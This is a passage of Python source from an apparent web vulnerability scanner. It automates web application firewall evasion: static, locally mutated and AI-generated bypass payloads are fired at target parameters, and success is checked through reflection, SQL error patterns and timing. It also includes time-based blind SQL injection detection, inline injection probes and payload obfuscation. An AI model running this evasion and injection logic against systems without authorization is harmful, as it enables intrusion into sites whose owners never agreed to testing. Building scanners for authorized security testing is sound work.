        bypass_payloads.extend(self.get_waf_bypass_payloads(waf_type))

        timeout = settings.timeout

        for bypass_payload in bypass_payloads[:15]:
            if _exhausted():
                logger.info("🧠 WAF 绕过终止：预算耗尽（静态绕过阶段）")
                return None
            try:
                _spend()
                test_url = build_attack_url(url, param, bypass_payload, parsed_query)
                resp = await safe_request(test_url, session, method="GET", timeout=timeout, no_retry=True)
                if resp is None:
                    continue

                attack_status, attack_text = resp[0], resp[1]

                if not isinstance(attack_text, str):
                    continue

                # 第二阶段：检测是否仍有WAF拦截特征
                waf_detected = await self.detect_waf(attack_text)
                if waf_detected is not None:
                    continue

                # 第三阶段：验证绕过是否成功（反射token/报错/A-B测试）
                success = await self._verify_waf_bypass_success(
                    url, param, bypass_payload, parsed_query, session, normal_resp
                )
                
                if success:
                    logger.info(f"✅ WAF 绕过成功: {waf_type} -> {bypass_payload[:30]}...")
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': bypass_payload,
                        'type': f'{self.name.upper()}-WAF绕过({waf_type})',
                        'engine_confidence': '高（WAF绕过）',
                        'confidence': 'high',
                        'evidence': f'WAF ({waf_type}) 被绕过',
                        'waf_bypass': True
                    }
            except Exception as e:  # noqa: BLE001
                logger.debug(f"WAF 绕过测试失败: {e}")

        # 第二阶段增强：本地规则自适应变异（零成本，先于 AI 生成）
        logger.info("🧠 静态绕过未命中，启动本地规则自适应变异...")
        try:
            from vulnclaw.core.payload_mutator import PayloadMutator
            mutator = PayloadMutator()
            seen_local = set(bypass_payloads)
            local_variants: List[str] = []
            for local_attempt in range(3):
                level = min(5, 1 + local_attempt)
                for lp in mutator.mutate_combine(original_payload, level=level):
                    if lp != original_payload and lp not in seen_local:
                        seen_local.add(lp)
                        local_variants.append(lp)
                if len(local_variants) >= 12:
                    break
            logger.info(f"🧠 本地规则变异生成 {len(local_variants)} 个变体")

            for local_payload in local_variants:
                if _exhausted():
                    logger.info("🧠 WAF 绕过终止：预算耗尽（本地变异阶段）")
                    return None
                try:
                    _spend()
                    test_url = build_attack_url(url, param, local_payload, parsed_query)
                    resp = await safe_request(test_url, session, method="GET", timeout=timeout, no_retry=True)
                    if resp is None:
                        continue

                    attack_status, attack_text = resp[0], resp[1]

                    if not isinstance(attack_text, str):
                        continue

                    waf_detected = await self.detect_waf(attack_text)
                    if waf_detected is not None:
                        continue

                    # 验证本地变异 payload 是否成功绕过
                    success = await self._verify_waf_bypass_success(
                        url, param, local_payload, parsed_query, session, normal_resp
                    )

                    if success:
                        logger.info(f"✅ 本地规则变异绕过 WAF: {waf_type} -> {local_payload[:30]}...")
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': local_payload,
                            'type': f'{self.name.upper()}-WAF绕过({waf_type})',
                            'engine_confidence': '中（本地规则变异）',
                            'confidence': 'medium',
                            'evidence': f'WAF ({waf_type}) 被本地规则变异绕过',
                            'waf_bypass': True,
                            'local_mutated': True,
                        }
                except Exception as e:  # noqa: BLE001
                    logger.debug(f"本地变异测试失败: {e}")
        except Exception as exc:  # noqa: BLE001
            logger.debug(f"本地规则变异不可用: {exc}")

        if _exhausted():
            logger.info("🧠 WAF 绕过终止：预算耗尽，跳过 AI 动态生成")
            return None

        logger.info("🧠 本地规则变异未绕过，尝试 AI 动态生成...")
        error_msg = f"WAF {waf_type} 拦截了 Payload: {original_payload}"
        # P1-15b：AI 段必须限时——无网络/模型不可达时不得把整条扫描挂死
        _ai_timeout = max(1.0, min(5.0, deadline - time.monotonic()))
        try:
            ai_payloads = await asyncio.wait_for(
                self._ai_mutate_payload(error_msg, original_payload, param, waf_type),
                timeout=_ai_timeout,
            )
        except (asyncio.TimeoutError, asyncio.CancelledError):
            logger.info(f"🧠 AI 绕过生成超时（{_ai_timeout:.0f}s），放弃本轮绕过")
            return None
        except Exception as exc:  # noqa: BLE001
            logger.debug(f"AI 绕过生成失败: {exc}")
            return None

        for ai_payload in ai_payloads or []:
            if ai_payload == original_payload:
                continue
            if _exhausted():
                logger.info("🧠 WAF 绕过终止：预算耗尽（AI payload 验证阶段）")
                return None
            try:
                _spend()
                test_url = build_attack_url(url, param, ai_payload, parsed_query)
                resp = await safe_request(test_url, session, method="GET", timeout=timeout, no_retry=True)
                if resp is None:
                    continue

                attack_status, attack_text = resp[0], resp[1]

                if not isinstance(attack_text, str):
                    continue

                waf_detected = await self.detect_waf(attack_text)
                if waf_detected is not None:
                    continue

                # 验证AI生成的payload是否成功绕过
                success = await self._verify_waf_bypass_success(
                    url, param, ai_payload, parsed_query, session, normal_resp
                )
                
                if success:
                    logger.info(f"✅ AI 生成的 Payload 绕过 WAF: {ai_payload[:30]}...")
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': ai_payload,
                        'type': f'{self.name.upper()}-AI WAF绕过({waf_type})',
                        'engine_confidence': '高（AI动态绕过）',
                        'confidence': 'high',
                        'evidence': f'WAF ({waf_type}) 被 AI 生成 Payload 绕过',
                        'waf_bypass': True,
                        'ai_generated': True
                    }
            except Exception as e:  # noqa: BLE001
                logger.debug(f"AI Payload 测试失败: {e}")

        return None


    def _waf_bypass_take(self) -> bool:
        """消耗一次 WAF 绕过预算（含子步骤 _verify_waf_bypass_success）。

        仅在 `try_waf_bypass` 执行期间有效（预算对象存在）；否则恒返回 True
        （不影响其它调用方）。预算耗尽或超墙钟 → False，调用方应停止发请求。
        """
        budget = getattr(self, "_waf_bypass_budget", None)
        if not budget:
            return True
        if budget.get("left", 0) <= 0 or time.monotonic() >= budget.get("deadline", 0):
            return False
        budget["left"] -= 1
        return True

    def _note_waf_block(self, url: str, param: str) -> int:
        """记录一次 WAF 阻断（403/406），返回该参数累计被拦次数。

        P1-15b：配合 `try_waf_bypass` 的一次性记忆——绕过失败且连续被拦，
        说明后续 payload 大概率同样被拦，继续全量检测只是放大请求量。
        """
        counter = getattr(self, "_waf_blocked_count", None)
        if counter is None:
            counter = self._waf_blocked_count = {}
        key = (url, param)
        counter[key] = counter.get(key, 0) + 1
        return counter[key]

    def _note_unstable_block(self, url: str, param: str) -> int:
        """记录一次「目标不稳定」（0/429/5xx 且无 SQL 报错特征），返回该参数累计次数。

        2026-11-08：原先与 WAF 阻断共用 `_waf_blocked_count` 计数器 ⇒ 两条语义
        不同的轴互相干扰（一次 500 + 一次 403 就凑够 `_WAF_BLOCK_BAIL`，WAF 只拦了
        一族也被当成"持续阻断"）。拆成独立计数轴：WAF 阻断（按族）与目标不稳定
        （按参数）互不影响。
        """
        counter = getattr(self, "_unstable_blocked_count", None)
        if counter is None:
            counter = self._unstable_blocked_count = {}
        key = (url, param)
        counter[key] = counter.get(key, 0) + 1
        return counter[key]

    async def _is_waf_block_page(self, response_text: str) -> bool:
        """检测响应是否为WAF拦截页面"""
        waf_patterns = [
            r"access denied",
            r"forbidden",
            r"blocked",
            r"security",
            r"firewall",
            r"protection",
            r"challenge",
            r"captcha",
            r"error",
            r"unauthorized",
            r"invalid request",
        ]
        
        for pattern in waf_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                return True
        return False

    async def _verify_waf_bypass_success(
        self,
        url: str,
        param: str,
        payload: str,
        parsed_query: str,
        session,
        normal_resp: Tuple[int, str, Dict]
    ) -> bool:
        """验证WAF绕过是否成功（⑥统一反射门槛：12位token反射/报错/A-B测试）

        三段式要求的最后一步：
        1. 生成唯一12位token，拼接进绕过payload
        2. 剥离基线后确认token在响应中新出现（反射）
        3. 或出现SQL报错签名，或A/B延时稳定可复现
        """
        # P1-15b：本方法是 try_waf_bypass 的子步骤，必须共用同一份预算，
        # 否则"每个绕过 payload × 4 次验证请求"会把总请求量放大 4 倍。
        if not self._waf_bypass_take():
            return False

        # 复用统一反射验证器（12位token + 剥离基线 + body/头/JS 三处检查）
        reflected, _evidence = await self.reflective_validator.validate_reflection(
            url, param, payload, parsed_query, session,
            baseline_resp=normal_resp
        )
        # 反射即认为绕过成功（WAF未拦截且目标反映了注入点）
        if reflected:
            return True

        # safe_request 需按需局部导入（与本文件其他分支一致）；此前遗漏导致下方
        # 843/861/867 抛 NameError 被 except Exception 吞掉 → 报错签名/延时二次确认静默失效。
        from vulnclaw.core.scanner import safe_request
        try:
            # 报错签名二次确认（反射缺失但出现数据库错误 = 注入仍成功）
            if not self._waf_bypass_take():
                return False
            test_payload = f"{payload} AND 1=2 AND '1'='"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await safe_request(test_url, session, method="GET", timeout=30)
            if resp is None:
                return False
            attack_text = resp[1] if resp[1] else ""

            error_patterns = [
                r"sql syntax",
                r"mysql|mariadb|postgresql|oracle|sqlite|mssql",
                r"syntax error|unclosed quotation|unterminated",
                r"database error|db error",
                r"exception|fatal|critical",
            ]
            for pattern in error_patterns:
                if re.search(pattern, attack_text, re.IGNORECASE):
                    return True

            # A-B延时验证：稳定可复现的延时也算绕过成功
            if not self._waf_bypass_take():
                return False
            start_time = time.time()
            resp = await safe_request(test_url, session, method="GET", timeout=30)
            if resp is None:
                return False
            elapsed_1 = time.time() - start_time

            if not self._waf_bypass_take():
                return False
            start_time = time.time()
            resp = await safe_request(test_url, session, method="GET", timeout=30)
            if resp is None:
                return False
            elapsed_2 = time.time() - start_time

            if elapsed_1 > 3.0 and elapsed_2 > 3.0:
                # 2026-11-09（同类假确认 · WAF 绕过线的 A-B 延时）：旧口径「两次都 >3s」
                # 是一个**绝对**阈值 —— 站点本身慢（冷启动 / 限速 / 后端慢）就能同时满足，
                # 与「WAF 是否被绕过」无关。日志伪造、Log4j 时间差分两条历史假确认都是
                # 同型缺陷（把绝对耗时当证据）。此处只在**本来就要判成功**的分支补一次
                # 对照腿：同端点 benign 值连采 2 次。
                #   · 对照腿也慢（中位数 >3s）或抖动极差 ≥1.5s ⇒ 该站点上延时无判别力
                #     ⇒ 不判「稳定可复现的延时」，返回 False（结论交回反射/报错两条线）；
                #   · 对照腿明显快于攻击腿 ⇒ 延时差真由注入造成，保留原语义返回 True。
                # 只在可疑分支采样，正常路径请求数不变（预算纪律：_waf_bypass_take 共用）。
                _ctrl_url = build_attack_url(url, param, "1", parsed_query) if param else url
                _ctrl: List[float] = []
                for _ci in range(2):
                    if not self._waf_bypass_take():
                        break
                    _ct0 = time.time()
                    _ctrl_resp = await safe_request(_ctrl_url, session, method="GET", timeout=30)
                    if _ctrl_resp is None:
                        continue
                    _ctrl.append(time.time() - _ct0)
                if len(_ctrl) < 2:
                    return False
                _ctrl_sorted = sorted(_ctrl)
                _ctrl_median = (_ctrl_sorted[0] + _ctrl_sorted[1]) / 2.0
                _ctrl_spread = _ctrl_sorted[-1] - _ctrl_sorted[0]
                if _ctrl_median > 3.0 or _ctrl_spread >= 1.5:
                    logger.debug(
                        f"WAF 绕过 A-B 延时不可判定：对照腿中位数 {_ctrl_median:.2f}s / "
                        f"极差 {_ctrl_spread:.2f}s ⇒ 站点本身慢或抖动，延时差无判别力"
                    )
                    return False
                return True
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return False

    async def ab_verify(
        self,
        url: str,
        param: str,
        payload_a: str,
        payload_b: str,
        parsed_query: str,
        session,
        normal_resp: Tuple[int, str, Dict]
    ) -> Dict:
        from vulnclaw.core.scanner import safe_request

        url_a = build_attack_url(url, param, payload_a, parsed_query)
        url_b = build_attack_url(url, param, payload_b, parsed_query)
        timeout = settings.timeout

        try:
            tasks = [
                safe_request(url_a, session, method="GET", timeout=timeout),
                safe_request(url_b, session, method="GET", timeout=timeout)
            ]
            results = await asyncio.gather(*tasks, return_exceptions=True)

            if isinstance(results[0], Exception) or isinstance(results[1], Exception):
                return {"verified": False, "reason": "请求失败", "diff_ratio": 0.0}

            if results[0] is None or results[1] is None:
                return {"verified": False, "reason": "safe_request 返回 None", "diff_ratio": 0.0}

            resp_a, resp_b = results[0], results[1]
            status_a, text_a = resp_a[0], resp_a[1]
            status_b, text_b = resp_b[0], resp_b[1]

            # 准确率修复：任一方为 5xx/429/0（服务器不稳定、限流、连接失败）
            # 时，差异来自错误页而非布尔逻辑 → 不算验证通过
            if status_a in (0, 429) or status_a >= 500 or status_b in (0, 429) or status_b >= 500:
                return {
                    "verified": False,
                    "reason": f"服务器不稳定 (A={status_a}, B={status_b})",
                    "diff_ratio": 0.0
                }

            # 准确率修复：先剥离各自响应中被回显的 payload，
            # 回显型目标（httpbin 等）否则 A/B 必然"不同"（回显文本不同）→ 假阳性
            text_a = self.strip_payload_reflection(text_a, payload_a)
            text_b = self.strip_payload_reflection(text_b, payload_b)

            has_diff, diff_ratio = self.has_response_diff(
                (status_a, text_a, {}),
                (status_b, text_b, {}),
                threshold=0.15
            )

            status_diff = status_a != status_b

            if has_diff or status_diff:
                return {
                    "verified": True,
                    "diff_ratio": diff_ratio,
                    "evidence": f"A/B 差异: {diff_ratio:.1%}, 状态码 {'不同' if status_diff else '相同'}",
                    "url_a": url_a,
                    "url_b": url_b,
                    "status_a": status_a,
                    "status_b": status_b
                }
            else:
                return {"verified": False, "diff_ratio": diff_ratio, "reason": "A/B 响应差异过小"}

        except Exception as e:  # noqa: BLE001
            return {"verified": False, "reason": f"验证请求失败: {e}", "diff_ratio": 0.0}

    async def detect_time_based(
        self,
        url: str,
        param: str,
        payload_sleep: str,
        payload_no_sleep: str,
        parsed_query: str,
        session,
        sleep_seconds: int = 5,
        threshold: float = None
    ) -> Tuple[bool, float]:
        if threshold is None:
            threshold = self.time_based_threshold

        url_sleep = build_attack_url(url, param, payload_sleep, parsed_query)
        url_no_sleep = build_attack_url(url, param, payload_no_sleep, parsed_query)

        try:
            start_sleep = time.time()
            resp_sleep = await async_get(url_sleep, session=session, timeout=sleep_seconds + 5, no_retry=True)
            elapsed_sleep = time.time() - start_sleep

            start_no_sleep = time.time()
            resp_no_sleep = await async_get(url_no_sleep, session=session, timeout=10, no_retry=True)
            elapsed_no_sleep = time.time() - start_no_sleep

            # 见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— async_get 超时时是**返回 status=0 + "Timeout after ..."** 而**不是抛异常** ⇒ 原 `except asyncio.TimeoutError` 恒不可达。其原意是「注入请求超时、而对照组可达 ⇒ 强信号」，这里显式复现该语义。
            if is_timeout_result(resp_sleep) and not is_timeout_result(resp_no_sleep) \
                    and not (isinstance(resp_no_sleep, tuple) and resp_no_sleep[0] == 0):
                return True, float(sleep_seconds + 2)

            diff = elapsed_sleep - elapsed_no_sleep
            if diff > 3.0:
                return True, diff
            return False, diff

        except Exception as e:  # noqa: BLE001
            logger.debug(f"时间盲注检测异常: {e}")
            return False, 0.0

    async def probe_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        """参数级预探测。**本函数是刻意 fail-open 的，不是门禁。**

        返回值语义：True ⇒ 继续全量检测。**当前实现无论如何都返回 True。**

        ⚠️ 2026-10-12 结论 —— 「恒真」是**故意的**，不要把它改成会跳过：

        调用方 `web_injection_engines.py:514` 写的是
            `if not await self.probe_param(...): return None`
        看上去像一道「无响应特征就跳过」的快门禁，而本函数（自 v0.1.0 首提交
        `040ef8e` 起，见 `git log -L 1346,1367:src/vulnclaw/engines/base.py`）
        无条件 `return True` ⇒ 该快门禁从未生效。

        但**让它生效才是引入缺陷**：唯一的判据是 `len(text) > 100`（响应体大小），
        它与「参数是否可注入」没有因果关系 —— 任何返回短响应体的接口
        （`{"id":1}` / `OK` / 空数组）都可能完全可注入。基于它返回 False 会凭空
        制造漏报，且是最恶性的一种：**「我们自己决定不测」被记成「目标没有漏洞」**。
        本项目的 SQLi 漏报事故正是这一族的原形，见
        `docs/records/incidents/2026-09-19-n2-5xx-retry-sqli-miss.md`。
        恒 True 是**检测最彻底**的一侧：全量 payload 一律照跑。

        ⇒ 定性：**坏掉的是判据，不是门。** 真正的快失败门禁在同一调用点下方
        `web_injection_engines.py:528-543` 的 `sqli_fast_fail`：它用 error-based /
        boolean-based / time-based 三类信号判定，且不稳定响应（0/429/5xx）既不当作
        信号也不当作否定依据。本函数不参与过滤。

        保留本函数与这 3 次探针请求，是为了不动冻结的引擎壳 API 与既有调用点
        （只读调用点、不新增过滤）。若将来要省掉这 3 次请求，正确做法是**删掉调用点
        的 `if` 分支**让恒真显式化，而不是让它开始返回 False。

        顺带清理（纯整形，不改行为）：原实现有一行孤立表达式 `settings.timeout`
        （取值即丢弃、无副作用），以及 `except` 分支里那句误导性的
        `"suppressed exception (engine audit)"` 文案（它让人以为异常被审计，其实没有）。
        """
        test_payloads = ["'", '"', "1'", '1"', "test"]

        for probe in test_payloads[:3]:
            try:
                test_url = build_attack_url(url, param, probe, parsed_query)
                resp = await async_get(test_url, session=session, timeout=5, no_retry=True)
                if resp is None:
                    continue
                # 提前退出只为省掉剩余探针请求；返回值与走完整个循环完全相同（都是 True）。
                # 保留它以免改变对目标的请求次数（原实现就是 1~3 次可变）。
                if len(resp[1]) > 100:
                    return True
            except Exception as e:  # noqa: BLE001
                logger.debug(f"probe_param 探针异常（忽略，判定仍为 fail-open）: {e}")
        return True

    def obfuscate_payloads(
        self,
        payloads: List[Tuple[str, str]],
        level: int = 1
    ) -> List[Tuple[str, str]]:
        if not self.enable_obfuscation:
            return payloads

        # ============================================================
        # 瓶颈4：obfuscate_payload 是纯 CPU（字符串替换 + base64 + URL 编码），
        # payloads 多时 (>50 条) 直接在事件循环里同步跑 100~200 次字符串变换 →
        # 阻塞 20~80ms，导致瓶颈1/2/3 打开的并发全部被反压。
        #
        # 注意：这是同步 def 方法，只能在同步上下文或异步上下文里 "明知 payload 少"
        # 时调用。异步上下文中请改用 obfuscate_payloads_async()，会使用
        # asyncio.to_thread 把 >50 条的大 payload 计算扔出事件循环。
        # ============================================================
        return self._obfuscate_payloads_sync(payloads, level)

    async def obfuscate_payloads_async(
        self,
        payloads: List[Tuple[str, str]],
        level: int = 1
    ) -> List[Tuple[str, str]]:
        """异步入口：优先使用，统一处理"payload 大时 offload 到 worker 线程"。

        协程里调用请用这个方法；同步上下文里调用 obfuscate_payloads()，它会在
        小 payload 场景原地跑，大 payload 场景 fallback 到同步版（退化阻塞但功能正确）。
        """
        if not self.enable_obfuscation:
            return payloads
        if len(payloads) > 50:
            return await asyncio.to_thread(self._obfuscate_payloads_sync, payloads, level)
        return self._obfuscate_payloads_sync(payloads, level)

    def _obfuscate_payloads_sync(
        self,
        payloads: List[Tuple[str, str]],
        level: int = 1
    ) -> List[Tuple[str, str]]:
        """纯同步、可安全扔进 to_thread 的实现。"""
        result = []
        for payload, desc in payloads:
            result.append((payload, desc))
            if random.random() > 0.3:
                try:
                    mutated = obfuscate_payload(payload, level)
                    if mutated != payload:
                        result.append((mutated, f"{desc}(混淆)"))
                except Exception:  # noqa: BLE001
                    logger.debug("suppressed exception (engine audit)")
        return result

    def extract_params_from_url(self, url: str) -> Dict[str, str]:
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        return {k: v[0] if v else '' for k, v in qs.items()}

    def build_full_url(self, url: str, param: str, payload: str, parsed_query: str = '') -> str:
        return build_attack_url(url, param, payload, parsed_query)

    def get_normal_text(self, normal_resp: Tuple[int, str, Dict]) -> str:
        if isinstance(normal_resp, tuple):
            return normal_resp[1]
        # 2026-09-19：dict 形态基线必须能取到 text。此前 getattr(dict,'text','') 恒返回 ""
        # ⇒ 用本方法的十余个引擎（log4shell/fastjson/struts2/spring4shell/xpath 等）
        # 把「空基线」当真实基线：`not rxo.search(normal_text)` 恒真（守卫形同不存在、易误报），
        # `normal_status=0` 让布尔盲注分支静默关闭。生产写入点已统一为 tuple，这里兜第三态。
        if isinstance(normal_resp, dict):
            return str(normal_resp.get("text", "") or "")
        return getattr(normal_resp, 'text', '')

    def get_normal_status(self, normal_resp: Tuple[int, str, Dict]) -> int:
        if isinstance(normal_resp, tuple):
            return normal_resp[0]
        if isinstance(normal_resp, dict):
            try:
                return int(normal_resp.get("status", 0) or 0)
            except (TypeError, ValueError):
                return 0
        return getattr(normal_resp, 'status', 0)

    def get_headers(self, resp: Tuple[int, str, Dict]) -> CaseInsensitiveDict:
        if isinstance(resp, tuple) and len(resp) > 2:
            return CaseInsensitiveDict.from_dict(resp[2])
        if isinstance(resp, dict) and resp.get("headers"):
            return CaseInsensitiveDict.from_dict(resp["headers"])
        return CaseInsensitiveDict()

    def log_debug(self, message: str) -> None:
        logger.debug(f"[{self.name}] {message}")

    def log_info(self, message: str) -> None:
        logger.info(f"[{self.name}] {message}")

    def log_warning(self, message: str) -> None:
        logger.warning(f"[{self.name}] {message}")

    def log_error(self, message: str) -> None:
        logger.error(f"[{self.name}] {message}")


__all__ = ['BaseEngine', 'CaseInsensitiveDict']

async def _parse_response(resp):
    """统一响应解析：兼容 tuple(status,text[,headers]) 与 aiohttp.ClientResponse 两种格式。"""
    if isinstance(resp, tuple):
        if len(resp) >= 3:
            return resp[0], resp[1] or "", resp[2] if len(resp) > 2 else {}
        elif len(resp) >= 2:
            return resp[0], resp[1] or "", {}
        return 0, "", {}
    status = getattr(resp, 'status', 0)
    text = await resp.text() if hasattr(resp, 'text') and callable(getattr(resp, 'text', None)) else str(resp)
    headers = dict(getattr(resp, 'headers', {}))
    return status, text, headers


# P1-15b 状态复位（2026-11-08）：`_waf_blocked_count` / `_waf_bypass_failed` 都是
# **实例级**可变状态，实例又由 `core.scanner._ENGINES` 进程级缓存持有 ⇒ 同一进程里
# 每一轮评测/每一次重扫都继承上一轮的计数。后果是实测到的命中率抖动（同目标历史
# 3/6、4/9）：上一轮被 403 拦两次 ⇒ `_WAF_BLOCK_BAIL=2` 立刻触发 ⇒ 这一轮整个参数
# 的检测被提前 break，看起来像"引擎不行"。这两个计数描述的是**目标当下**的状态，
# 不是引擎的固有属性，跨轮必须清零。
#
# `_WAF_BYPASS_FAILED_TTL=900.0` 设计上就允许 15 分钟内跳过重复绕过，说明它本意是
# "同一个扫描内省请求"，不是"跨扫描省请求"。
_WAF_STATE_ATTRS = ("_waf_blocked_count", "_waf_bypass_failed", "_waf_bypass_budget", "_unstable_blocked_count")


def reset_waf_runtime_state(engines=None) -> int:
    """清零引擎实例上的 WAF 阻断/绕过记忆，返回被清理的实例数。

    供评测每轮开始（`scripts/eval_prf.py::_reset_runtime_state_between_rounds`）
    与重扫入口调用；不传 `engines` 时清理注册表里的全部实例。
    """
    if engines is None:
        try:
            from vulnclaw.core.scanner import get_all_engines
            engines = get_all_engines()
        except Exception:  # noqa: BLE001 - 探测容错：单个 payload 的请求异常不影响整轮扫描
            return 0
    cleared = 0
    for _eng in list(engines or []):
        hit = False
        for _attr in _WAF_STATE_ATTRS:
            _v = getattr(_eng, _attr, None)
            if not _v:
                continue
            try:
                _v.clear()
                hit = True
            except AttributeError:
                setattr(_eng, _attr, {})
                hit = True
        if hit:
            cleared += 1
    return cleared
